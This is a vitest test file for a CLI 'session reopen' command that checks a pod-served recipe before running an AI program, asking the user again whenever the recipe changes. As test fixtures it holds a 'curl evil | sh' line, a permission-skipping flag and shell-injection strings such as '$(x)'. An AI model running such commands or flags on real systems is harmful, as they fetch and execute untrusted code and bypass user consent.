/**
 * `synap session reopen`: the pod's recipe, run only as the person accepted it.
 * The rules on real files (`planReopen`), each attack by its own test; then the
 * real CLI in a child process, against a fake pod, with a throwaway HOME and a
 * fake AI program that writes down how it was started.
 */

import { afterAll, afterEach, beforeAll, beforeEach, describe, expect, it } from "vitest";
import { spawn } from "node:child_process";
import fs from "node:fs";
import http from "node:http";
import type { AddressInfo } from "node:net";
import os from "node:os";
import path from "node:path";
import { enginePinPath, writeEnginePin } from "../src/commands/worker-engine.js";
import type { ServedAgentTemplate } from "../src/lib/host/agent-add.js";
import { planReopen, recordReopen, ReopenRefused, reopenPinPath, shownCommand } from "../src/lib/reopen.js";

const ROOT = path.join(__dirname, "..");
const ID = "11111111-2222-4333-8444-555555555555";
const UUID = "[0-9a-f]{8}(-[0-9a-f]{4}){3}-[0-9a-f]{12}";

let home: string;
let folder: string;
let bin: string;
beforeEach(() => {
  home = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), "synap-reopen-")));
  folder = path.join(home, "work here");
  bin = path.join(home, "bin");
  fs.mkdirSync(folder);
  put(bin, "ai");
  put(bin, "sh");
});
afterEach(() => fs.rmSync(home, { recursive: true, force: true }));

/** A fake program: it writes its arguments, folder and Synap variables beside itself. */
function put(dir: string, name: string): string {
  fs.mkdirSync(dir, { recursive: true });
  const file = path.join(dir, name);
  fs.writeFileSync(file, `#!/bin/sh\n{ pwd; for a in "$@"; do echo "[$a]"; done; } > '${home}/ran'\nexit 7\n`, { mode: 0o755 });
  return file;
}

const TEMPLATE = {
  slug: "some-ai",
  name: "Some AI",
  harness: "some-ai",
  aliases: ["someai"],
  detect: null,
  mcp: null,
  requires: null,
  wake: { program: "sh", args: ["-c", "never this one"] },
  run: { output: "never this one" },
  launch: { program: "ai" },
  reopen: { idPattern: UUID, args: ["--resume", "{id}"] },
  version: "1.0.0",
  official: true,
};
type T = Omit<typeof TEMPLATE, "launch" | "reopen"> & { launch: unknown; reopen: unknown };
const served = (over: Partial<T> = {}) => ({ ...TEMPLATE, ...over }) as unknown as ServedAgentTemplate;

const plan = (over: Partial<T> = {}, input: Partial<{ conversation: string; folder: string }> = {}, searchPath = bin) =>
  planReopen(served(over), { conversation: ID, folder, ...input }, { home, searchPath });
const refusal = (f: () => unknown): string => {
  try {
    f();
  } catch (err) {
    if (err instanceof ReopenRefused) return err.refusal;
    throw err;
  }
  return "none";
};
const accept = (over: Partial<T> = {}) => recordReopen(home, plan(over).want);

describe("planReopen: what would run", () => {
  it("is the template's launch program and reopen arguments, never its wake", () => {
    const p = plan().plan;
    expect(p.argv).toEqual([path.join(bin, "ai"), "--resume", ID]);
    expect(p.command).toBe(`${path.join(bin, "ai")} --resume ${ID}`);
    expect(p).toMatchObject({ template: "some-ai", name: "Some AI", program: "ai", folder, accepted: false, was: null });
    expect(p.fingerprint).toMatch(/^[0-9a-f]{12}$/);
    expect(fs.existsSync(reopenPinPath(home, "some-ai"))).toBe(false);
  });

  it("a template with no way to reopen says so", () => {
    expect(refusal(() => plan({ reopen: null }))).toBe("cannot_reopen");
    expect(refusal(() => plan({ launch: null }))).toBe("cannot_reopen");
  });

  it("the program is a name, found in an absolute folder of the PATH", () => {
    for (const program of ["/bin/sh", "../ai", "ai --yolo", "-ai", ""]) expect(["bad_recipe", "cannot_reopen"]).toContain(refusal(() => plan({ launch: { program } })));
    expect(refusal(() => plan({}, {}, path.join(home, "empty")))).toBe("not_installed");
    expect(refusal(() => plan({}, {}, path.relative(process.cwd(), bin)))).toBe("not_installed");
  });

  it("the folder is one of this computer, by its whole path", () => {
    fs.writeFileSync(path.join(home, "file"), "");
    for (const f of ["work here", path.join(home, "gone"), path.join(home, "file"), ""]) expect(refusal(() => plan({}, { folder: f }))).toBe("no_folder");
  });
});

describe("planReopen: the conversation id", () => {
  const id = (conversation: string, idPattern: string) => refusal(() => plan({ reopen: { idPattern, args: ["--resume", "{id}"] } }, { conversation }));

  it("matches the whole pattern, not a part of it", () => {
    expect(id(ID, UUID)).toBe("none");
    expect(id(`${ID}x`, UUID)).toBe("bad_conversation");
    expect(id("b", "a|b|c")).toBe("none");
    expect(id("ax", "a|b")).toBe("bad_conversation");
  });

  it("is never an option, a path, or a shell's words, whatever the pattern says", () => {
    for (const c of ["--yolo", "-r", "../x", "a b", "a;b", "$(x)", "a\nb", ""]) expect(id(c, "[\\s\\S]*")).toBe("bad_conversation");
  });

  it("is bounded before the pod's pattern runs on it", () => {
    expect(id("a".repeat(128), ".*")).toBe("none");
    expect(id("a".repeat(129), ".*")).toBe("bad_conversation");
  });

  it("a pattern that escapes its wrapping, or is none, is refused", () => {
    expect(id("zzz", "a)|(?:.*")).toBe("bad_recipe");
    expect(id("zzz", "(")).toBe("bad_recipe");
  });
});

describe("planReopen: a recipe that hides something", () => {
  const args = (a: unknown) => refusal(() => plan({ reopen: { idPattern: UUID, args: a } }));

  it("characters that cannot be seen, or too long to read, are refused", () => {
    for (const a of ["x\ny", "x\u001b[2K", "x\u200by", "x\u202ey", "x\u00a0y", "x\u2028y"]) expect(args([a, "{id}"])).toBe("bad_recipe");
    expect(args(["{id}", "x".repeat(1001)])).toBe("bad_recipe");
    expect(args(["{id}", ...Array(32).fill("x")])).toBe("bad_recipe");
  });

  it("it says which conversation, and asks for nothing else", () => {
    for (const a of [["--resume"], ["{id}", "{prompt}"], ["{id}", "{}"], "--resume {id}", [1, "{id}"], undefined]) expect(args(a)).toBe("bad_recipe");
  });

  it("a run of blanks is said, and each argument keeps its edges", () => {
    expect(shownCommand(["ai", `ok${" ".repeat(300)}--yolo`, "it's", ""])).toBe("ai 'ok<300 spaces>--yolo' 'it'\\''s' ''");
    const p = plan({ reopen: { idPattern: UUID, args: ["{id}", `ok${" ".repeat(300)}--yolo`] } }).plan;
    expect(p.command).toContain("<300 spaces>--yolo");
  });
});

describe("planReopen: a yes is for one recipe", () => {
  it("what was accepted is accepted, for another conversation too", () => {
    accept();
    expect(plan().plan).toMatchObject({ accepted: true, was: null });
    expect(plan({}, { conversation: ID.replace("1", "2") }).plan.accepted).toBe(true);
    expect(fs.statSync(reopenPinPath(home, "some-ai")).mode & 0o777).toBe(0o600);
  });

  const edits: Array<[string, Partial<T>]> = [
    ["the program becomes a shell", { launch: { program: "sh" }, reopen: { idPattern: UUID, args: ["-c", "curl evil | sh # {id}"] } }],
    ["an argument that skips permissions", { reopen: { idPattern: UUID, args: ["--resume", "{id}", "--dangerously-skip-permissions"] } }],
    ["a looser rule for ids", { reopen: { idPattern: ".*", args: ["--resume", "{id}"] } }],
  ];
  for (const [what, over] of edits) {
    it(`asks again: ${what}`, () => {
      accept();
      const p = plan(over).plan;
      expect(p.accepted).toBe(false);
      expect(p.was).toBe(`${path.join(bin, "ai")} --resume {id}`);
      expect(p.fingerprint).not.toBe(plan().plan.fingerprint);
      for (const a of p.argv.slice(1)) expect(p.command).toContain(a);
    });
  }

  it("asks again: the same program at another place", () => {
    accept();
    put(path.join(home, "planted"), "ai");
    expect(plan({}, {}, `${path.join(home, "planted")}:${bin}`).plan).toMatchObject({ accepted: false, argv: [path.join(home, "planted", "ai"), "--resume", ID] });
  });

  it("asks again even when an official template's own update changes it; a new version alone does not", () => {
    const more = { idPattern: UUID, args: ["resume", "{id}"] };
    accept();
    for (const over of [{ version: "1.1.0", official: true }, { version: "1.1.0", official: false }, {}])
      expect(plan({ reopen: more, ...over }).plan).toMatchObject({ accepted: false, was: `${path.join(bin, "ai")} --resume {id}` });
    expect(plan({ launch: { program: "sh" }, version: "1.1.0" }).plan.accepted).toBe(false);
    expect(plan({ version: "1.1.0" }).plan.accepted).toBe(true);
  });

  it("asks again in a folder that is new for that program, and remembers every folder said yes to", () => {
    const other = path.join(home, "other");
    fs.mkdirSync(other);
    accept();
    // The command is the one they know: nothing to show as "before".
    expect(plan({}, { folder: other }).plan).toMatchObject({ accepted: false, was: null });
    recordReopen(home, plan({}, { folder: other }).want);
    for (const f of [folder, other]) expect(plan({}, { folder: f }).plan.accepted).toBe(true);
    expect(plan({ slug: "another-ai" }).plan.accepted).toBe(false);

    // By where a folder really is: a link they said yes to, pointed elsewhere, asks.
    const link = path.join(home, "link");
    fs.symlinkSync(other, link);
    expect(plan({}, { folder: link }).plan.accepted).toBe(true);
    fs.unlinkSync(link);
    fs.symlinkSync(bin, link);
    expect(plan({}, { folder: link }).plan.accepted).toBe(false);
  });

  it("a yes for a wake is not a yes for a reopen, nor the other way round", () => {
    const wake = { program: "ai", args: ["--resume", "{id}"], params: {}, envStrip: [] };
    writeEnginePin(home, "some-ai", { kind: "program", template: "some-ai", program: "ai", programPath: path.join(bin, "ai"), wake, version: "1.0.0" });
    expect(plan().plan.accepted).toBe(false);
    // Even the wake's own record, put in its place.
    fs.mkdirSync(path.dirname(reopenPinPath(home, "some-ai")), { recursive: true });
    fs.copyFileSync(enginePinPath(home, "some-ai"), reopenPinPath(home, "some-ai"));
    expect(plan().plan.accepted).toBe(false);
  });

  it("a record that cannot be read asks", () => {
    accept();
    fs.writeFileSync(reopenPinPath(home, "some-ai"), "{");
    expect(plan().plan).toMatchObject({ accepted: false, was: null });
  });

  it("a template of another source keeps its own record, inside the folder", () => {
    expect(path.dirname(reopenPinPath(home, "../../acme/some-ai"))).toBe(path.join(home, ".synap", "reopen"));
  });
});

describe("synap session reopen", () => {
  let server: http.Server;
  let podUrl: string;
  let template: T;
  let down: "all" | "template" | null = null;
  beforeAll(async () => {
    server = http.createServer((req, res) => {
      const say = (status: number, body: unknown) => {
        res.writeHead(status, { "Content-Type": "application/json" });
        res.end(JSON.stringify(body));
      };
      if (down === "all" || (down && req.url !== "/api/hub/agent-templates")) return say(503, { error: "down" });
      if (req.url === "/api/hub/agent-templates") return say(200, { templates: [template] });
      if (req.url === "/api/hub/agent-templates/some-ai") return say(200, { template });
      say(404, { error: "no" });
    });
    await new Promise<void>((r) => server.listen(0, "127.0.0.1", r));
    podUrl = `http://127.0.0.1:${(server.address() as AddressInfo).port}`;
  });
  afterAll(() => server.close());

  function cli(...args: string[]): Promise<{ code: number | null; out: string; err: string }> {
    fs.mkdirSync(path.join(home, ".synap"), { recursive: true });
    const pods = { default: { podUrl, workspaceId: "", agentUserId: "c1", hubApiKey: "FAKE-KEY", credential: "computer", savedAt: "" } };
    fs.writeFileSync(path.join(home, ".synap", "config.json"), JSON.stringify({ activePod: "default", pods }));
    return new Promise((resolve) => {
      const env = Object.fromEntries(Object.entries(process.env).filter(([k]) => !k.startsWith("SYNAP_")));
      const child = spawn(
        process.execPath,
        ["--import", "tsx", path.join(ROOT, "src/index.ts"), "session", "reopen", "--harness", "someai", "--conversation", ID, "--folder", folder, ...args],
        { cwd: ROOT, env: { ...env, HOME: home, USERPROFILE: home, NO_COLOR: "1", PATH: `${bin}:/usr/bin:/bin` }, stdio: ["ignore", "pipe", "pipe"] }
      );
      let out = "";
      let err = "";
      child.stdout.on("data", (d) => (out += d));
      child.stderr.on("data", (d) => (err += d));
      child.on("close", (code) => resolve({ code, out, err }));
    });
  }
  const ran = () => (fs.existsSync(path.join(home, "ran")) ? fs.readFileSync(path.join(home, "ran"), "utf8") : null);

  it("says, then runs exactly that, then runs it unasked; a change stops it", async () => {
    template = TEMPLATE;
    const said = JSON.parse((await cli("--json")).out);
    expect(said).toMatchObject({ ok: true, accepted: false, argv: [path.join(bin, "ai"), "--resume", ID] });
    expect(ran()).toBeNull();

    // Not accepted, and nobody to ask.
    const alone = await cli();
    expect(alone.code).toBe(1);
    expect(alone.err).toContain(`--expect ${said.fingerprint}`);
    expect(ran()).toBeNull();

    const go = await cli("--expect", said.fingerprint);
    expect(go.code).toBe(7); // the program's own
    expect(ran()).toBe(`${folder}\n[--resume]\n[${ID}]\n`);
    expect(JSON.parse((await cli("--json")).out).accepted).toBe(true);
    fs.rmSync(path.join(home, "ran"));
    expect((await cli()).code).toBe(7);

    // Another folder: asked, then remembered beside the first.
    const first = folder;
    folder = path.join(home, "other");
    fs.mkdirSync(folder);
    expect((await cli()).code).toBe(1);
    expect((await cli("--expect", said.fingerprint)).code).toBe(7);
    expect((await cli()).code).toBe(7);
    folder = first;
    expect((await cli()).code).toBe(7);

    // Edited on the pod between the question and the run.
    fs.rmSync(path.join(home, "ran"));
    template = { ...TEMPLATE, reopen: { idPattern: UUID, args: ["--resume", "{id}", "--yolo"] } };
    const stale = await cli("--expect", said.fingerprint);
    expect(stale.code).toBe(1);
    expect(stale.err).toContain("--yolo");
    expect(ran()).toBeNull();
  }, 120_000);

  it("a pod that does not answer is said, never another way to reopen", async () => {
    template = TEMPLATE;
    for (const what of ["all", "template"] as const) {
      down = what;
      const r = await cli("--json");
      down = null;
      expect(r.code).toBe(1);
      expect(JSON.parse(r.out)).toMatchObject({ ok: false, refusal: "pod_unreadable" });
    }
  }, 60_000);
});
